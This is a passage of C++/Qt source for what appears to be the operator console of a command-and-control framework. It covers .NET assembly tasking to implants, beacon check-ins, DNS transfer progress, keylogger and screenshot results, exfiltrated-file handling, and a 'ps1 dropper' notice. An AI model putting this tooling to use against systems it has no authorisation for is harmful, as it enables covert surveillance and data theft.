        summary << QStringList{QStringLiteral("PE parse"), QStringLiteral("failed or not a PE image")};
    }
    addTableTab(QStringLiteral("Summary"), {QStringLiteral("Field"), QStringLiteral("Value")},
                summary, QStringLiteral("No summary"));

    QList<QStringList> dotnetRows;
    const QJsonObject cli = pe.value(QStringLiteral("dotnet")).toObject();
    if (cli.isEmpty()) {
        dotnetRows << QStringList{QStringLiteral(".NET metadata"),
                                  QStringLiteral("native image or metadata not parsed")};
    } else {
        dotnetRows << QStringList{QStringLiteral("CLR version"), cli.value(QStringLiteral("clr_version")).toString()}
                   << QStringList{QStringLiteral("Metadata version"), cli.value(QStringLiteral("metadata_version")).toString()}
                   << QStringList{QStringLiteral("Metadata RVA"), hex(cli.value(QStringLiteral("metadata_rva")))}
                   << QStringList{QStringLiteral("Metadata size"), number(cli.value(QStringLiteral("metadata_size")))}
                   << QStringList{QStringLiteral("Metadata header"),
                                  QStringLiteral("%1.%2")
                                      .arg(number(cli.value(QStringLiteral("metadata_major"))),
                                           number(cli.value(QStringLiteral("metadata_minor"))))}
                   << QStringList{QStringLiteral("Flags"), hex(cli.value(QStringLiteral("flags")))}
                   << QStringList{QStringLiteral("Entry-point token"), hex(cli.value(QStringLiteral("entry_point_token")))}
                   << QStringList{QStringLiteral("Streams"), [&cli]() {
                          QStringList values;
                          for (const QJsonValue &value :
                               cli.value(QStringLiteral("streams")).toArray()) {
                              values << value.toString();
                          }
                          return values.join(QStringLiteral(", "));
                      }()};
    }
    addTableTab(QStringLiteral(".NET info"), {QStringLiteral("Field"), QStringLiteral("Value")},
                dotnetRows, QStringLiteral("No .NET metadata"));

    QList<QStringList> importRows;
    const QJsonArray imports = pe.value(QStringLiteral("imports")).toArray();
    for (const QJsonValue &value : imports) {
        const QJsonObject import = value.toObject();
        const QString dll = import.value(QStringLiteral("dll")).toString();
        const QJsonArray functions = import.value(QStringLiteral("functions")).toArray();
        if (functions.isEmpty()) {
            importRows << QStringList{dll, QStringLiteral("(none)")};
        } else {
            for (const QJsonValue &function : functions) {
                importRows << QStringList{dll, function.toString()};
            }
        }
    }
    addTableTab(QStringLiteral("Imports"), {QStringLiteral("DLL"), QStringLiteral("Function")},
                importRows, QStringLiteral("No imports"));

    QList<QStringList> exportRows;
    const QJsonArray exportFunctions =
        pe.value(QStringLiteral("exports")).toObject().value(QStringLiteral("functions")).toArray();
    for (const QJsonValue &value : exportFunctions) {
        const QJsonObject exportFunction = value.toObject();
        exportRows << QStringList{
            exportFunction.value(QStringLiteral("name")).toString(),
            number(exportFunction.value(QStringLiteral("ordinal"))),
            hex(exportFunction.value(QStringLiteral("function_rva")))};
    }
    addTableTab(QStringLiteral("Exports"),
                {QStringLiteral("Name"), QStringLiteral("Ordinal"), QStringLiteral("Function RVA")},
                exportRows, QStringLiteral("No exports"));

    QList<QStringList> sectionRows;
    const QJsonArray sections = pe.value(QStringLiteral("sections")).toArray();
    for (const QJsonValue &value : sections) {
        const QJsonObject section = value.toObject();
        sectionRows << QStringList{
            section.value(QStringLiteral("name")).toString(),
            hex(section.value(QStringLiteral("virtual_address"))),
            number(section.value(QStringLiteral("virtual_size"))),
            number(section.value(QStringLiteral("size_of_raw_data"))),
            hex(section.value(QStringLiteral("pointer_to_raw_data"))),
            hex(section.value(QStringLiteral("characteristics")))};
    }
    addTableTab(QStringLiteral("Sections"),
                {QStringLiteral("Name"), QStringLiteral("VA"), QStringLiteral("VSize"),
                 QStringLiteral("Raw size"), QStringLiteral("Raw pointer"),
                 QStringLiteral("Characteristics")},
                sectionRows, QStringLiteral("No sections"));

    QList<QStringList> directoryRows;
    const QJsonArray directories = pe.value(QStringLiteral("directories")).toArray();
    for (const QJsonValue &value : directories) {
        const QJsonObject directory = value.toObject();
        directoryRows << QStringList{
            directory.value(QStringLiteral("name")).toString(),
            hex(directory.value(QStringLiteral("virtual_address"))),
            number(directory.value(QStringLiteral("size")))};
    }
    addTableTab(QStringLiteral("Directories"),
                {QStringLiteral("Name"), QStringLiteral("RVA"), QStringLiteral("Size")},
                directoryRows, QStringLiteral("No directories"));

    auto *buttons = new QDialogButtonBox(QDialogButtonBox::Close);
    buttons->button(QDialogButtonBox::Close)->setDefault(true);
    connect(buttons, &QDialogButtonBox::rejected, &dialog, &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addWidget(tabs);
    root->addWidget(buttons);
    dialog.resize(840, 560);
    dialog.exec();
}

void MainWindow::runSelectedDotnet()
{
    const QJsonObject record = selectedArtifactRecord(m_dotnetsTable);
    if (!requireSelection(statusMessageSink(), !record.isEmpty(),
                          QStringLiteral("a .NET file"))) {
        return;
    }

    QDialog dialog(this);
    dialog.setObjectName(QStringLiteral("dotnetRunDialog"));
    frameDialog(&dialog, QStringLiteral("Run .NET file"));

    auto *form = new QFormLayout;
    const QString version = record.value(QStringLiteral("dotnet_version")).toString();
    auto *fileLabel = new QLabel(QStringLiteral("%1  (%2, .NET %3)")
                                     .arg(record.value(QStringLiteral("name")).toString(),
                                          QString::number(record.value(QStringLiteral("id")).toDouble(), 'f', 0),
                                          version.isEmpty() ? QStringLiteral("version unknown") : version));
    fileLabel->setTextInteractionFlags(Qt::TextSelectableByMouse);
    fileLabel->setWordWrap(true);
    form->addRow(QStringLiteral("File"), fileLabel);

    auto *modeCombo = new QComboBox;
    modeCombo->setObjectName(QStringLiteral("dotnetRunModeCombo"));
    modeCombo->addItem(QStringLiteral("inline — host .NET Framework 4.x in the implant"),
                       QStringLiteral("inline"));
    modeCombo->addItem(QStringLiteral("subproc — spawn as a normal process"),
                       QStringLiteral("subproc"));
    modeCombo->setToolTip(QStringLiteral(
        "inline hosts .NET Framework 4.x assemblies in the implant process;\n"
        "subproc spawns the executable as a normal process (Framework, modern\n"
        "single-file .NET, or native)."));
    form->addRow(QStringLiteral("Mode"), modeCombo);

    auto *agentEdit = new QLineEdit;
    agentEdit->setObjectName(QStringLiteral("dotnetRunAgentEdit"));
    agentEdit->setText(m_selectedAgentId);
    agentEdit->setPlaceholderText(QStringLiteral("agent id"));
    agentEdit->setToolTip(QStringLiteral("The implant that receives the dotnet task"));
    form->addRow(QStringLiteral("Agent id"), agentEdit);

    auto *hint = new QLabel(QStringLiteral(
        "The selected file's stored bytes ride to the implant when the task "
        "dispatches. The mode is always explicit."));
    hint->setWordWrap(true);

    auto *buttons = makeOkCancelBox(&dialog);
    buttons->button(QDialogButtonBox::Ok)->setObjectName(QStringLiteral("dotnetRunOkButton"));
    buttons->button(QDialogButtonBox::Cancel)->setObjectName(QStringLiteral("dotnetRunCancelButton"));
    connect(buttons, &QDialogButtonBox::accepted, &dialog, &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addLayout(form);
    root->addWidget(hint);
    root->addWidget(buttons);

    if (dialog.exec() != QDialog::Accepted) {
        return;
    }

    const QString agentId = agentEdit->text().trimmed();
    if (agentId.isEmpty()) {
        showStatusMessage(QStringLiteral("enter an agent id"), kStatusGuardMs);
        return;
    }
    if (agentId != m_selectedAgentId) {
        selectAgentRow(agentId);
        if (selectedAgentId() != agentId) {
            scheduleAgentRefresh();
            showStatusMessage(QStringLiteral("unknown agent '%1'").arg(agentId),
                              kStatusGuardMs);
            return;
        }
    }
    const QString mode = modeCombo->currentData().toString();
    // Back through the typed-command path so the dispatch is echoed and
    // registered exactly like `dotnet inline|subproc <id>`.
    runCommandLine(dotnetLibrary(mode).runCommand(record));
}

void MainWindow::deleteDotnet()
{
    deleteArtifact(dotnetLibrary());
}

void MainWindow::onDotnetRowChanged(int row, int)
{
    onArtifactRowChanged(dotnetLibrary(), row);
}

// ---------------------------------------------------------------- websocket

void MainWindow::onWsEvent(const QJsonObject &event)
{
    // Everything the hub broadcasts is a server-side event: it lands in
    // the Event log tab first, then the per-view handling below routes
    // it to the console / tables it belongs to.
    recordServerEvent(event);
    // The graph follows the same hub stream (agent_*/listener_* structure
    // changes, check-in attribution); it ignores every other event kind.
    m_graphView->applyEvent(event);

    const QString type = event.value(QStringLiteral("type")).toString();
    const QString agentId = event.value(QStringLiteral("agent_id")).toString();

    if (type == QLatin1String("agent_checkin")) {
        const QJsonValue via = event.value(QStringLiteral("listener_id"));
        // Pure telemetry — hidden at the default Info level.
        appendAgentLog(agentId, via.isString()
                                    ? QStringLiteral("checked in via listener %1")
                                          .arg(via.toString())
                                    : QStringLiteral("checked in (main port)"),
                       kLogDebug);
        scheduleAgentRefresh();
        if (agentId == m_selectedAgentId) {
            scheduleTaskRefresh();
        }
    } else if (type == QLatin1String("dns_progress")) {
        // Live transfer telemetry for one implant's DNS exchange: the
        // server mirrors the implant's own "k/N packets" progress for both
        // directions (upload slices and response fetches). Telemetry —
        // Debug level; release implants report it too.
        const QString direction =
            event.value(QStringLiteral("direction")).toString();
        const qint64 done =
            static_cast<qint64>(event.value(QStringLiteral("done")).toDouble());
        const qint64 total =
            static_cast<qint64>(event.value(QStringLiteral("total")).toDouble());
        if (!direction.isEmpty() && total > 0) {
            appendAgentLog(agentId,
                           QStringLiteral("%1 progress %2/%3 packets (%4%)")
                               .arg(direction, QString::number(done),
                                    QString::number(total),
                                    QString::number(done * 100 / total)),
                           kLogDebug);
        }
    } else if (type == QLatin1String("agent_created") ||
               type == QLatin1String("agent_updated")) {
        const QJsonObject agent = event.value(QStringLiteral("agent")).toObject();
        appendAgentLog(agent.value(QStringLiteral("id")).toString(),
                       QStringLiteral("event: %1").arg(type), kLogDebug);
        scheduleAgentRefresh();
    } else if (type == QLatin1String("agent_deleted")) {
        // Redundant-telemetry echo of the REST confirmation (which the
        // originating client already saw at Info); Debug hides it at the
        // default level. The cleanup is the shared one — the originating
        // client runs it from both paths, idempotently.
        appendConsole(QStringLiteral("event: agent deleted — %1").arg(agentId), kLogDebug);
        cleanupAgentDeletion(agentId);
    } else if (type == QLatin1String("listener_created") ||
               type == QLatin1String("listener_updated")) {
        const QJsonObject listener = event.value(QStringLiteral("listener")).toObject();
        // The REST confirmation ("listener created: ...") already shows at
        // Info; this ws echo is redundant telemetry.
        appendConsole(QStringLiteral("event: %1 — listener %2 (%3)")
                          .arg(type, listener.value(QStringLiteral("name")).toString(),
                               listener.value(QStringLiteral("id")).toString()),
                      kLogDebug);
        // Event payloads carry no runtime fields (socket status); the REST
        // refresh does.
        scheduleListenerRefresh();
    } else if (type == QLatin1String("listener_deleted")) {
        const QString listenerId = event.value(QStringLiteral("listener_id")).toString();
        // Same level split as the listener REST confirmation; shared
        // cleanup, run idempotently from both paths by the originating
        // client.
        appendConsole(QStringLiteral("event: listener deleted — %1").arg(listenerId),
                      kLogDebug);
        cleanupListenerDeletion(listenerId);
    } else if (type == QLatin1String("listener_bind_error")) {
        const QString listenerId = event.value(QStringLiteral("listener_id")).toString();
        const QString error = event.value(QStringLiteral("error")).toString();
        appendConsole(QStringLiteral("event: listener %1 bind error: %2")
                          .arg(listenerId, error));
        scheduleListenerRefresh();
    } else if (type == QLatin1String("task_created") ||
               type == QLatin1String("task_dispatched")) {
        const QJsonObject task = event.value(QStringLiteral("task")).toObject();
        const QString taskAgent = task.value(QStringLiteral("agent_id")).toString();
        // Console-dispatched commands are echoed as they are typed; skip the
        // generic line so the console reads like a beacon session. TimeLoop
        // iterations carry the args.loop tag — their [loop i/N] result line
        // is the only announcement they need.
        if (!matchConsoleDispatch(task, false) &&
            !loopIterationOf(task, nullptr)) {
            appendAgentLog(taskAgent,
                          QStringLiteral("event: %1 — task %2 (%3)")
                              .arg(type,
                                   QString::number(task.value(QStringLiteral("id")).toDouble(),
                                                         'f', 0),
                                   task.value(QStringLiteral("type")).toString()),
                          kLogDebug);
        }
        if (taskAgent == m_selectedAgentId) {
            scheduleTaskRefresh();
        }
    } else if (type == QLatin1String("task_complete")) {
        const QJsonObject task = event.value(QStringLiteral("task")).toObject();
        const QJsonValue result = event.value(QStringLiteral("result"));
        const QString taskAgent = task.value(QStringLiteral("agent_id")).toString();
        const bool fromConsole = matchConsoleDispatch(task, false);
        // TimeLoop iterations whose dispatch entry is already gone (the
        // first iteration consumed it, or another client started the
        // loop) still render beacon-style: the args.loop tag is the
        // dispatch record they need.
        const bool isLoop = !fromConsole && loopIterationOf(task, nullptr);
        if (!fromConsole && !isLoop) {
            appendAgentLog(taskAgent,
                          QStringLiteral("event: task %1 (%2) completed")
                              .arg(QString::number(task.value(QStringLiteral("id")).toDouble(),
                                                    'f', 0),
                                   task.value(QStringLiteral("type")).toString()),
                          kLogDebug);
        }
        // Structured viewers are per-agent: enum_dir feeds the owning
        // implant's file tree, ps its process snapshot, and a new capture
        // refreshes its gallery — even while another implant is on screen
        // (the data waits in that agent's cache until it is selected).
        const QString taskType = task.value(QStringLiteral("type")).toString();
        const QJsonObject resultObj = result.toObject();
        if (taskType == QLatin1String("enum_dir")) {
            const QString summary = m_filesBrowser->ingestResult(
                taskAgent, resultObj.value(QStringLiteral("stdout")).toString());
            if (!summary.isEmpty()) {
                appendAgentLog(taskAgent, summary);
            }
        } else if (taskType == QLatin1String("ps")) {
            m_processTree->ingestPs(
                taskAgent, resultObj.value(QStringLiteral("stdout")).toString());
        } else if (taskType == QLatin1String("screenshot")) {
            // A new capture landed: refetch the whole gallery so the cache
            // (and the tab, when this implant is on screen) shows every
            // shot, newest first, server-side order.
            m_api.listScreenshots(taskAgent);
        } else if (taskType == QLatin1String("download") ||
                   (taskType == QLatin1String("bof") &&
                    !resultObj.value(QStringLiteral("data_b64")).isNull())) {
            // A pulled file (download) or a BOF-exfiltrated file (bof, via
            // the CALLBACK_FILE* shims - the result carries data_b64 only
            // when a file landed) is in the server's `downloads` table:
            // refetch the whole list so the cache (and the tab, when this
            // implant is on screen) shows every download, newest first.
            m_api.listDownloads(taskAgent);
        } else if (taskType == QLatin1String("del")) {
            // The file (or empty dir) is gone on the implant: drop it
            // from the Files tab's cached tree so the list stops showing
            // it (failed deletes leave the cache untouched). The status
            // lives on the task row (record_result updates it before the
            // event goes out); the result row has no status field.
            const QString path = task.value(QStringLiteral("args")).toObject()
                                     .value(QStringLiteral("path")).toString();
            const QString status =
                task.value(QStringLiteral("status")).toString();
            m_filesBrowser->applyRemoteDelete(taskAgent, path,
                                              status == QLatin1String("done"));
        }
        if (taskAgent == m_selectedAgentId) {
            scheduleTaskRefresh();
            if (fromConsole) {
                // Beacon output belongs in the console whether or not the
                // task table row happens to be selected.
                matchConsoleDispatch(task, true); // consume
                showTaskResult(task, result, true);
            } else if (isLoop) {
                // TimeLoop iteration: [loop i/N]-prefixed beacon output,
                // same buffer rules as a dispatched command.
                showTaskResult(task, result, true);
            } else if (taskType == QLatin1String("keylog")) {
                // Keylogger auto-flush: the implant reports each delta
                // against the id of the task that STARTED capture, long
                // after that task's console-dispatch entry was consumed
                // by its first result. Render beacon-style (as if the
                // operator had typed 'keylog flush') while the agent is
                // on screen; the Jobs table shows the newest result.
                showTaskResult(task, result, true);
            } else {
                // Show the result directly if this is the selected task.
                QTableWidgetItem *current = m_tasksTable->currentItem();
                if (current &&
                    current->data(Qt::UserRole).toString() ==
                        QString::number(task.value(QStringLiteral("id")).toDouble(),
                                        'f', 0)) {
                    showTaskResult(task, result, false);
                }
            }
        } else if (fromConsole || isLoop) {
            // The command was typed for this implant but another one is on
            // screen: the output still lands in its own log buffer (the
            // console shows it when the operator switches back). Only the
            // selection-scoped chrome (Jobs refresh, task-row rendering)
            // stays behind. A TimeLoop iteration lands the same way — its
            // loop tag is the only dispatch record it needs.
            matchConsoleDispatch(task, true); // consume (no-op for loops)
            showTaskResult(task, result, true);
        }
    } else if (type == QLatin1String("payload_created")) {
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        // The REST "payload N building" confirmation already shows at Info.
        appendConsole(QStringLiteral("event: payload %1 building for agent %2")
                          .arg(QString::number(payload.value(QStringLiteral("id")).toDouble(),
                                               'f', 0))
                          .arg(payload.value(QStringLiteral("agent_id")).toString()),
                      kLogDebug);
        schedulePayloadRefresh();
    } else if (type == QLatin1String("payload_ready")) {
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        const QString idText = QString::number(payload.value(QStringLiteral("id")).toDouble(),
                                               'f', 0);
        appendConsole(QStringLiteral("event: payload %1 ready (%2 bytes)")
                          .arg(idText)
                          .arg(QString::number(payload.value(QStringLiteral("size")).toDouble(),
                                               'f', 0)));
        if (payload.value(QStringLiteral("artifact")).toString() == QLatin1String("ps1")) {
            appendConsole(QStringLiteral("ps1 dropper ready — download and run it on "
                                         "the target (the implant is embedded)"));
        }
        schedulePayloadRefresh();
    } else if (type == QLatin1String("payload_failed")) {
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        appendConsole(QStringLiteral("event: payload %1 FAILED")
                          .arg(QString::number(payload.value(QStringLiteral("id")).toDouble(),
                                               'f', 0)));
        const QString log = payload.value(QStringLiteral("log")).toString();
        if (!log.isEmpty()) {
            appendConsole(log);
        }
        schedulePayloadRefresh();
    } else if (type == QLatin1String("payload_deleted")) {
        const qint64 payloadId =
            event.value(QStringLiteral("payload_id")).toVariant().toLongLong();
        appendConsole(QStringLiteral("event: payload %1 deleted").arg(payloadId),
                      kLogDebug);
        schedulePayloadRefresh();
    } else if (type == QLatin1String("hosting_updated")) {
        // Live echo of a hosting settings change (possibly made by
        // another client): same object the REST confirmation carries, so
        // the shared cache updater refreshes the status label — without
        // its console line, the Event log row covers the echo.
        applyHostingUpdate(event.value(QStringLiteral("hosting")).toObject(), false);
        appendConsole(QStringLiteral("event: %1").arg(type), kLogDebug);
    }
}

// ---------------------------------------------------------------- event log
//
// The Event log tab is the SERVER's log: beacon check-ins and first
// connections, the task lifecycle, listener/payload changes, operator
// logins and the client's own connection state. Two feeds land in it:
//
//   - live: every hub broadcast (recordServerEvent, called from
//     onWsEvent before the per-view routing), plus connection-state and
//     API-error lines;
//   - history: the server's persisted audit rows (GET /api/v1/events)
//     fetched on connect (onEventsReceived) — logins and task completions
//     that happened before this client came up.
//
// The event kinds BOTH feeds carry — auth logins/failed attempts and
// task completions — go through one shared row formatter
// (formatSharedEventRow below), so a replayed row cannot drift from
// the live one; every other kind is feed-specific.
//
// The buffer is capped like the console buffers; the category filter is
// applied at render time, so switching it never loses entries. The
// per-implant logs stay in the bottom console — this tab never shows
// implant output, only server-side events.

// The ONE row formatter for the event kinds both feeds carry (plan
// §4.1): operator auth (logins / failed attempts) and task completions.
// The live hub broadcast and the persisted audit history describe the
// same events with the same fields — the hub puts them at the top
// level (or under the record object), the audit row nests them under
// "payload" — so one implementation renders both and the rows cannot
// drift: same category, label, details shape and bad flag. *fields* is
// the object the kind's fields live in for that feed (the hub event
// itself, its nested task record, or the audit payload); *agentLabel*
// is the task agent's display name where the feed has resolved one —
// empty omits the clause, which is how the audit rows render (no agent
// record to resolve, no caches consulted at seed time) the shorter
// form of the same sentence. The kinds live here and nowhere else;
// the call sites route to it by kind equality.
static void formatSharedEventRow(const QString &kind, const QJsonObject &fields,
                                 const QString &agentLabel,
                                 QString &category, QString &label,
                                 QString &details, bool &bad)
{
    if (kind == QLatin1String("user_login")) {
        category = QStringLiteral("auth");
        label = QStringLiteral("user login");
        details = QStringLiteral("%1 logged in from %2")
                      .arg(fields.value(QStringLiteral("username")).toString(),
                           fields.value(QStringLiteral("ip")).toString());
        return;
    }
    if (kind == QLatin1String("user_login_failed")) {
        category = QStringLiteral("auth");
        label = QStringLiteral("login failed");
        bad = true;
        details = QStringLiteral("bad credentials for '%1' from %2")
                      .arg(fields.value(QStringLiteral("username")).toString(),
                           fields.value(QStringLiteral("ip")).toString());
        return;
    }
    // task_complete
    category = QStringLiteral("tasks");
    label = QStringLiteral("task complete");
    const QString status = fields.value(QStringLiteral("status")).toString();
    bad = status == QLatin1String("failed");
    // The id spelling differs per feed: the hub's nested task record
    // says "id", the audit payload persists "task_id". The type/agent
    // clauses are live-only (the audit row keeps just id + status), so
    // each renders when the feed carries it and the sentence shortens
    // instead of forking the format.
    QJsonValue idValue = fields.value(QStringLiteral("id"));
    if (idValue.isNull()) {
        idValue = fields.value(QStringLiteral("task_id"));
    }
    const QString type = fields.value(QStringLiteral("type")).toString();
    details = QStringLiteral("task %1").arg(QString::number(idValue.toDouble(), 'f', 0));
    if (!type.isEmpty()) {
        details += QStringLiteral(" (%1)").arg(type);
    }
    details += QStringLiteral(" %1").arg(status);
    if (!agentLabel.isEmpty()) {
        details += QStringLiteral(" on %1").arg(agentLabel);
    }
}

// Maps one hub broadcast onto an Event log row. Everything the server
// emits has a human label here; unknown types fall back to the raw JSON
// so no event is ever swallowed.
void MainWindow::recordServerEvent(const QJsonObject &event)
{
    const QString type = event.value(QStringLiteral("type")).toString();
    const QString stamp =
        QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss"));

    // Display-name helpers: resolve cached ids to names where we have
    // them (the caches lag a refresh behind; the raw id is the fallback).
    auto listenerName = [this](const QString &id) -> QString {
        if (id.isEmpty()) {
            return QStringLiteral("main port");
        }
        for (const QJsonValue &value : m_listeners) {
            const QJsonObject listener = value.toObject();
            if (listener.value(QStringLiteral("id")).toString() == id) {
                return listener.value(QStringLiteral("name")).toString();
            }
        }
        return id;
    };
    auto agentName = [this](const QString &id) -> QString {
        if (id.isEmpty()) {
            return QString();
        }
        for (const QJsonValue &value : m_agents) {
            const QJsonObject agent = value.toObject();
            if (agent.value(QStringLiteral("id")).toString() == id) {
                const QString name = agent.value(QStringLiteral("name")).toString();
                if (!name.isEmpty()) {
                    return name;
                }
                break;
            }
        }
        return id;
    };
    auto taskId = [](const QJsonObject &task) {
        return QString::number(task.value(QStringLiteral("id")).toDouble(), 'f', 0);
    };

    QString category = QStringLiteral("system");
    QString label = type;
    QString agentId = event.value(QStringLiteral("agent_id")).toString();
    QString details;
    bool bad = false;

    if (type == QLatin1String("agent_checkin")) {
        category = QStringLiteral("beacons");
        label = QStringLiteral("beacon check-in");
        details = QStringLiteral("checked in via %1")
                      .arg(listenerName(event.value(QStringLiteral("listener_id"))
                                            .toString()));
    } else if (type == QLatin1String("agent_created")) {
        // First check-in of a payload: the server just minted the agent
        // record — this is the "beacon connected" moment.
        category = QStringLiteral("beacons");
        label = QStringLiteral("beacon connected");
        const QJsonObject agent = event.value(QStringLiteral("agent")).toObject();
        agentId = agent.value(QStringLiteral("id")).toString();
        details = QStringLiteral("new implant '%1' checked in for the first time")
                      .arg(agent.value(QStringLiteral("name")).toString());
    } else if (type == QLatin1String("agent_updated")) {
        category = QStringLiteral("beacons");
        label = QStringLiteral("agent updated");
        const QJsonObject agent = event.value(QStringLiteral("agent")).toObject();
        agentId = agent.value(QStringLiteral("id")).toString();
        details = QStringLiteral("'%1' updated").arg(agentName(agentId));
    } else if (type == QLatin1String("agent_deleted")) {
        category = QStringLiteral("beacons");
        label = QStringLiteral("agent deleted");
        details = QStringLiteral("agent %1 removed").arg(agentName(agentId));
    } else if (type == QLatin1String("dns_progress")) {
        category = QStringLiteral("beacons");
        label = QStringLiteral("dns transfer progress");
        const QString direction =
            event.value(QStringLiteral("direction")).toString();
        const qint64 done =
            static_cast<qint64>(event.value(QStringLiteral("done")).toDouble());
        const qint64 total =
            static_cast<qint64>(event.value(QStringLiteral("total")).toDouble());
        details = total > 0
                      ? QStringLiteral("%1 %2/%3 packets (%4%) on %5")
                            .arg(direction, QString::number(done),
                                 QString::number(total),
                                 QString::number(done * 100 / total),
                                 agentName(agentId))
                      : direction;
    } else if (type == QLatin1String("task_created")) {
        category = QStringLiteral("tasks");
        label = QStringLiteral("task created");
        const QJsonObject task = event.value(QStringLiteral("task")).toObject();
        agentId = task.value(QStringLiteral("agent_id")).toString();
        details = QStringLiteral("task %1 (%2) queued for %3")
                      .arg(taskId(task), task.value(QStringLiteral("type")).toString(),
                           agentName(agentId));
    } else if (type == QLatin1String("task_dispatched")) {
        category = QStringLiteral("tasks");
        label = QStringLiteral("task dispatched");
        const QJsonObject task = event.value(QStringLiteral("task")).toObject();
        agentId = task.value(QStringLiteral("agent_id")).toString();
        details = QStringLiteral("task %1 (%2) sent to %3")
                      .arg(taskId(task), task.value(QStringLiteral("type")).toString(),
                           agentName(agentId));
    } else if (type == QLatin1String("task_complete")) {
        // Shared with the history feed (plan §4.1): the nested task
        // record carries the id/type/agent the audit row lacks, so the
        // live row renders the full sentence and history the short one.
        const QJsonObject task = event.value(QStringLiteral("task")).toObject();
        agentId = task.value(QStringLiteral("agent_id")).toString();
        formatSharedEventRow(type, task, agentName(agentId), category, label,
                             details, bad);
    } else if (type == QLatin1String("listener_created")) {
        category = QStringLiteral("listeners");
        label = QStringLiteral("listener created");
        const QJsonObject listener = event.value(QStringLiteral("listener")).toObject();
        details = QStringLiteral("'%1' at %2:%3")
                      .arg(listener.value(QStringLiteral("name")).toString(),
                           listener.value(QStringLiteral("host")).toString(),
                           QString::number(listener.value(QStringLiteral("port")).toInt()));
    } else if (type == QLatin1String("listener_updated")) {
        category = QStringLiteral("listeners");
        label = QStringLiteral("listener updated");
        const QJsonObject listener = event.value(QStringLiteral("listener")).toObject();
        details = QStringLiteral("'%1' updated").arg(listener.value(QStringLiteral("name")).toString());
    } else if (type == QLatin1String("listener_deleted")) {
        category = QStringLiteral("listeners");
        label = QStringLiteral("listener deleted");
        details = QStringLiteral("listener %1 removed")
                      .arg(event.value(QStringLiteral("listener_id")).toString());
    } else if (type == QLatin1String("listener_bind_error")) {
        category = QStringLiteral("listeners");
        label = QStringLiteral("listener bind error");
        bad = true;
        details = QStringLiteral("listener %1: %2")
                      .arg(event.value(QStringLiteral("listener_id")).toString(),
                           event.value(QStringLiteral("error")).toString());
    } else if (type == QLatin1String("payload_created")) {
        category = QStringLiteral("payloads");
        label = QStringLiteral("payload building");
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        details = QStringLiteral("payload %1 (%2 %3) building")
                      .arg(QString::number(payload.value(QStringLiteral("id")).toDouble(),
                                           'f', 0),
                           payload.value(QStringLiteral("artifact")).toString(),
                           payload.value(QStringLiteral("arch")).toString());
    } else if (type == QLatin1String("payload_ready")) {
        category = QStringLiteral("payloads");
        label = QStringLiteral("payload ready");
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        details = QStringLiteral("payload %1 ready (%2 bytes)")
                      .arg(QString::number(payload.value(QStringLiteral("id")).toDouble(),
                                           'f', 0),
                           QString::number(payload.value(QStringLiteral("size")).toDouble(),
                                           'f', 0));
    } else if (type == QLatin1String("payload_failed")) {
        category = QStringLiteral("payloads");
        label = QStringLiteral("payload failed");
        bad = true;
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        details = QStringLiteral("payload %1 build failed")
                      .arg(QString::number(payload.value(QStringLiteral("id")).toDouble(),
                                           'f', 0));
    } else if (type == QLatin1String("payload_deleted")) {
        category = QStringLiteral("payloads");
        label = QStringLiteral("payload deleted");
        details = QStringLiteral("payload %1 removed")
                      .arg(QString::number(
                          event.value(QStringLiteral("payload_id")).toDouble(), 'f', 0));
    } else if (type == QLatin1String("hosting_updated")) {
        category = QStringLiteral("payloads");
        label = QStringLiteral("payload hosting updated");
        const QJsonObject hosting = event.value(QStringLiteral("hosting")).toObject();
        const QString bindError = hosting.value(QStringLiteral("bind_error")).toString();
        // Name the endpoint the socket is/was bound to (an empty bind
        // falls back to the connected host) — same form as the console.
        const QString bind = hosting.value(QStringLiteral("bind")).toString().trimmed();
        const QString endpoint = bind.isEmpty()
            ? hostingReachableHost(hosting, m_host)
            : bind;
        const int port = hosting.value(QStringLiteral("port")).toInt();
        if (!bindError.isEmpty()) {
            bad = true;
            details = QStringLiteral("hosting bind error on %1:%2: %3")
                          .arg(endpoint)
                          .arg(port)
                          .arg(bindError);
        } else if (hosting.value(QStringLiteral("enabled")).toBool()) {
            details = QStringLiteral("serving on %1:%2 at %3")
                          .arg(endpoint)
                          .arg(port)
                          .arg(hosting.value(QStringLiteral("path")).toString());
        } else {
            details = QStringLiteral("hosting off (was bound to %1:%2)")
                          .arg(endpoint)
                          .arg(port);
        }
    } else if (type == QLatin1String("user_login") ||
               type == QLatin1String("user_login_failed")) {
        // Shared with the history feed (plan §4.1): the hub event
        // carries username/ip at the top level where the audit row
        // nests them under "payload" — one formatter renders both.
        agentId.clear();
        formatSharedEventRow(type, event, QString(), category, label, details,
                             bad);
    } else {
        // Unknown hub event: keep it visible as compact JSON rather than
        // dropping it on the floor.
        details = QString::fromLatin1(
                      QJsonDocument(event).toJson(QJsonDocument::Compact))
                      .left(400);
    }

    appendEventLog(stamp, category, label, agentId, details, bad);
}

// Appends one event. The buffer is capped (oldest dropped); a dropped
// entry that was on screen also leaves the table, so the two stay in
// sync. Appends incrementally when the entry matches the current filter
// (a full rebuild would re-render thousands of rows per check-in).
void MainWindow::appendEventLog(const QString &time, const QString &category,
                                const QString &label, const QString &agentId,
                                const QString &details, bool bad)
{
    const EventEntry entry{time, category, label, agentId, details, bad};
    m_eventLog.append(entry);
    while (m_eventLog.size() > kEventLogEntries) {
        const EventEntry dropped = m_eventLog.takeFirst();
        const QString filter = m_eventFilterBox->currentData().toString();
        if ((filter.isEmpty() || filter == dropped.category) &&
            m_eventLogTable->rowCount() > 0) {
            m_eventLogTable->removeRow(0);
        }
    }

    const QString filter = m_eventFilterBox->currentData().toString();
    if (!filter.isEmpty() && filter != category) {
        return; // buffered, but not shown under the current filter
    }
    // Tail-follow: stay pinned to the newest row while the operator is
    // reading the bottom of the log.
    QScrollBar *bar = m_eventLogTable->verticalScrollBar();
    const bool followTail = bar->maximum() - bar->value() <= 4;
    const int row = m_eventLogTable->rowCount();
    m_eventLogTable->insertRow(row);
    setEventRow(row, entry);
    if (followTail) {
        bar->setValue(bar->maximum());
    }
}

// Fills one table row from a buffered entry. Failure-ish events render
// in the theme's red accent so they stand out in a wall of check-ins.
